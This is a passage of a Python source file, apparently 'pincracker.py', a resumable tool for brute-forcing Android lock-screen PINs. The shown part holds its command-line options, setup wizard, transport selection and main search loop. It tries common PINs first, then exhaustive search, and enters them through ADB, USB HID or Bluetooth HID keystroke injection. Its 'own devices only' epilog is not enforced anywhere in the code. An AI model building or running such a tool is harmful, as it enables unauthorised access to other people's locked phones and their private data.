    return False, None, session.attempts - start_attempts


# ===== CLI =====


def build_parser() -> argparse.ArgumentParser:
    """Build the command-line argument parser."""
    parser = argparse.ArgumentParser(
        prog="pincracker.py",
        description="Single-file, offline, resumable PIN recovery for Termux.",
        epilog="For personal use on your own Android devices only.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument("--mode", choices=MODES, default="auto",
                        help="Operating mode; auto detects the best channel.")
    parser.add_argument("--diagnose", action="store_true",
                        help="Probe ADB / Bluetooth / serial and print a table, then exit.")
    parser.add_argument("--length", type=int, choices=LENGTHS, default=None,
                        help="Target PIN length (asks in wizard if no saved session).")
    parser.add_argument("--delay", type=float, default=None,
                        help="Seconds between attempts.")
    parser.add_argument("--strategy", choices=("full", "dictionary"), default=None,
                        help="Dictionary only, or dictionary + exhaustive brute force.")
    parser.add_argument("--max-attempts", type=int, default=None,
                        help="Stop after this many attempts in this run.")
    parser.add_argument("--fresh", action="store_true",
                        help="Ignore the saved session and run the wizard again.")
    parser.add_argument("--wizard", action="store_true",
                        help="Show the first-run wizard even if a session exists.")
    parser.add_argument("--dry-run", action="store_true",
                        help="Simulate a full run with no hardware.")
    parser.add_argument("--dry-run-pin", default=None,
                        help="PIN that succeeds in --dry-run mode.")
    parser.add_argument("--plain", action="store_true",
                        help="Force stdlib-only plain-text UI (no rich).")
    parser.add_argument("--adb-path", default="adb", help="Path to adb.")
    parser.add_argument("--adb-serial", default=None, help="ADB device serial.")
    parser.add_argument("--no-swipe", action="store_true",
                        help="Skip the swipe-up gesture after waking.")
    parser.add_argument("--submit-key", choices=("enter", "dpad_center"),
                        default="enter", help="ADB submit keyevent.")
    parser.add_argument("--serial-port", default=None,
                        help="Serial device path for usb-hid mode.")
    parser.add_argument("--ble-address", default=None,
                        help="Bluetooth address for ble-hid mode.")
    parser.add_argument("--bt-classic", action="store_true",
                        help="Use Classic L2CAP HID instead of BLE GATT.")
    parser.add_argument("--version", action="version", version=f"{APP_NAME} {VERSION}")
    return parser


def ask_int(ui: BaseUI, prompt: str, default: int, choices: Iterable[int]) -> int:
    """Ask for an integer with a guaranteed-safe default."""
    valid = tuple(choices)
    while True:
        answer = ui.ask(prompt, str(default)).strip()
        if not answer:
            return default
        try:
            value = int(answer)
        except ValueError:
            ui.say("Please enter a number, or press ENTER for the default.", "warn")
            continue
        if value in valid:
            return value
        ui.say(f"Please choose one of: {', '.join(str(v) for v in valid)}", "warn")


def ask_float(ui: BaseUI, prompt: str, default: float, minimum: float = 0.0) -> float:
    """Ask for a non-negative float with a guaranteed-safe default."""
    while True:
        answer = ui.ask(prompt, str(default)).strip()
        if not answer:
            return default
        try:
            value = float(answer)
        except ValueError:
            ui.say("Please enter a number, or press ENTER for the default.", "warn")
            continue
        if value >= minimum:
            return value
        ui.say(f"Please enter a value >= {minimum}.", "warn")


def run_wizard(ui: BaseUI, recommended: str) -> Session:
    """First-run setup: ENTER through every question gives a working config."""
    ui.panel("FIRST-RUN SETUP", [
        "Press ENTER at any question to accept the default.",
        "You can change any of these later with CLI flags.",
    ], "warn")
    length = ask_int(ui, "Target PIN length (4/6/8) [4]: ", 4, LENGTHS)
    strategy = ui.ask("Search strategy: full=dictionary+exhaustive, "
                      "dictionary=common only [full]: ", DEFAULT_STRATEGY).strip().lower()
    if strategy not in ("full", "dictionary"):
        strategy = DEFAULT_STRATEGY
    delay = ask_float(ui, "Delay between attempts in seconds [1.2]: ", DEFAULT_DELAY)
    mode = ui.ask(f"Operating mode [auto -> {recommended}]: ", "auto").strip().lower()
    if mode not in MODES:
        mode = "auto"
    session = Session(pin_length=length, strategy=strategy, delay=delay, mode=mode)
    session.save()
    ui.say(f"Setup saved to {STATE_FILE}.", "success")
    return session


def select_transport(mode: str, ui: BaseUI, args: argparse.Namespace) -> Transport:
    """Instantiate the chosen transport."""
    if mode == "adb":
        return AdbTransport(args.adb_path, args.adb_serial, args.no_swipe,
                            KEYCODE_DPAD_CENTER if args.submit_key == "dpad_center"
                            else KEYCODE_ENTER)
    if mode == "usb-hid":
        return UsbHidTransport(args.serial_port)
    if mode == "ble-hid":
        return BleHidTransport(args.ble_address, args.bt_classic)
    if mode == "manual":
        return ManualTransport(ui)
    raise TransportError(f"Unknown mode: {mode}")


def main(argv: Optional[list[str]] = None) -> int:
    """Entry point: setup, detect, wizard/resume, search, summary."""
    args = build_parser().parse_args(argv)
    STATE_DIR.mkdir(parents=True, exist_ok=True)
    LOGS_DIR.mkdir(parents=True, exist_ok=True)

    ui = make_ui(args.plain)
    ui.banner()
    if not HAS_RICH and not args.plain:
        ui.say("rich is not installed — using plain-text mode (everything still works).",
               "warn")

    probes = detect_modes(args, ui)
    recommended = recommend_mode(probes)
    if args.diagnose:
        ui.table("MODE DIAGNOSIS", ["MODE", "STATUS", "DETAIL"],
                 [[p.mode, "READY" if p.ok else "OFFLINE", p.detail] for p in probes])
        ui.say(f"Recommended mode: {recommended}", "mode")
        return 0

    ui.panel("AUTO-DETECTED MODES",
             [f"{p.mode:<9} {'READY ' if p.ok else 'OFFLINE'}  {p.detail}"
              for p in probes], "info")
    ui.say(f"Recommended: {recommended}", "mode")

    if args.dry_run:
        dictionary = dictionary_pins(args.length or 4)
        target = args.dry_run_pin or (dictionary[5] if len(dictionary) > 5
                                      else pin_at(0, args.length or 4))
        session = Session(
            pin_length=args.length or 4,
            strategy=args.strategy or DEFAULT_STRATEGY,
            delay=0.0,
            mode="dry-run",
        )
        state_path = STATE_DIR / "dry-run.session.json"
        log_path = DRY_LOG_FILE
        if state_path.exists():
            state_path.unlink()
    else:
        existing = None if args.fresh else Session.load()
        if existing is not None and existing.phase == "done" and existing.found_pin:
            ui.panel("ALREADY SOLVED", [
                f"Saved session already found PIN: {existing.found_pin}",
                "Run with --fresh to start a new search.",
                "Delete ./state and ./logs when done — they contain your PINs.",
            ], "success")
            return 0
        if existing is None or args.wizard or args.fresh:
            session = run_wizard(ui, recommended)
        else:
            session = existing
            ui.say(f"Auto-resuming saved session: {session.phase} "
                   f"at index {session.phase_index} "
                   f"({session.attempts} attempts logged).", "success")
        state_path = STATE_FILE
        log_path = LOG_FILE

    # CLI flags always override saved wizard values.
    if args.length is not None and args.length != session.pin_length:
        ui.say(f"--length {args.length} overrides saved length "
               f"{session.pin_length}; starting fresh.", "warn")
        session.pin_length = args.length
        session.phase = "dictionary"
        session.phase_index = 0
    if args.delay is not None:
        session.delay = max(0.0, args.delay)
    if args.strategy is not None:
        session.strategy = args.strategy
    if args.dry_run:
        session.delay = 0.0

    mode = ("dry-run" if args.dry_run else
            recommended if session.mode == "auto" else session.mode)
    if args.mode != "auto":
        mode = args.mode
    session.mode = mode
    session.save(state_path)

    try:
        transport: Transport = (DryRunTransport(target) if args.dry_run
                                else select_transport(mode, ui, args))
        transport.prepare()
    except TransportError as exc:
        ui.panel("CANNOT START MODE", [
            str(exc),
            "Try: python pincracker.py --diagnose",
            "Or force software-only mode: python pincracker.py --mode manual",
        ], "failure")
        return 1

    started = time.monotonic()
    try:
        found, pin, count = run_search(ui, transport, session, args,
                                       state_path, log_path)
    except KeyboardInterrupt:
        ui.say(f"Interrupted — progress saved to {state_path}. "
               "Just run ./run.sh again to resume.", "warn")
        return 130
    finally:
        transport.close()

    elapsed = format_duration(time.monotonic() - started)
    ui.summary(found, pin, [
        ("Mode", mode),
        ("PIN length", f"{session.pin_length} digits"),
        ("Strategy", session.strategy),
        ("Attempts this run", str(count)),
        ("Total attempts", str(session.attempts)),
        ("Elapsed", elapsed),
        ("State", str(state_path)),
        ("Log", str(log_path)),
    ])
    if found:
        ui.say("Delete ./state and ./logs when done — they contain your PINs.", "success")
    return 0 if found else 1


if __name__ == "__main__":
    sys.exit(main())
